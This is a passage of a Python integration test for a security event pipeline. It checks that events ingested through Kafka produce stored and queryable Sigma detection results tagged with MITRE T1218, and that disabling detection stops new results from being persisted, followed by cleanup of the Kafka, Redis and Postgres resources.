                    topic=e2e_topic,
                    key=contract.partition_key,
                    value=contract.envelope.model_dump(mode="json"),
                    headers={"X-Request-ID": contract.correlation.correlation_id},
                )

                hook = resolve_safe_runtime_detection_hook(settings)
                assert hook is not None
                bridge = KafkaIngestionBridge(
                    kafka=live_kafka,
                    ingestion_service=IngestionService(dedup_cache=live_redis),
                    detection_hook=hook,
                    session_factory=pg_fac,
                )
                matched = None
                for _ in range(30):
                    msg = await asyncio.to_thread(consumer.poll, 0.5)
                    if msg is None or (msg.error() is not None):
                        continue
                    out = await bridge.process_message(msg, consumer=consumer)
                    if out.ingestion_id == env_model.ingestion_id:
                        matched = out
                        break

                assert matched is not None
                assert matched.outcome == "persisted"
                assert matched.committed is True
                assert matched.event_id is not None

                async with pg_fac() as s:
                    k_rows, k_total = await query_detection_results(
                        s, source_event_id=matched.event_id
                    )
                    assert k_total >= 1
                    assert any("T1218" in row.mitre_techniques for row in k_rows)

                # Confirm Kafka-ingested detection result is queryable via Day 39 read-only API
                r_k_list = client.get(f"/api/v1/detections/results?source_event_id={matched.event_id}")
                assert r_k_list.status_code == 200
                assert r_k_list.json()["total"] >= 1

            # C. Live rollback to disabled stops persisting new detection results
            monkeypatch.setattr(settings, "SIGMA_DETECTION_ENABLED", False)
            rb_env = _make_sysmon_ps_envelope(f"{_LIVE_SENSOR_PREFIX}rb")
            redis_keys.append(build_raw_hash_dedup_key(rb_env["raw_hash"]))
            r_rb = client.post("/api/v1/events/ingest", json=rb_env)
            assert r_rb.status_code == 201
            rb_ev_id = r_rb.json()["event_id"]
            assert rb_ev_id is not None
            async with pg_fac() as s:
                rb_rows, rb_total = await query_detection_results(s, source_event_id=rb_ev_id)
                assert rb_total == 0
        finally:
            if consumer is not None:
                try:
                    await asyncio.to_thread(consumer.close)
                except Exception:
                    pass
            if e2e_topic is not None and live_kafka.admin is not None:
                try:
                    futs = await asyncio.to_thread(
                        live_kafka.admin.delete_topics, [e2e_topic], operation_timeout=5.0
                    )
                    for fut in futs.values():
                        try:
                            fut.result(timeout=5.0)
                        except Exception:
                            pass
                except Exception:
                    pass
            if live_redis.client is not None:
                for k in redis_keys:
                    try:
                        await live_redis.client.delete(k)
                    except Exception:
                        pass
            await live_kafka.close()
            await live_redis.close()
            await _cleanup(pg_fac)
            await pg_engine.dispose()

    asyncio.run(_run())
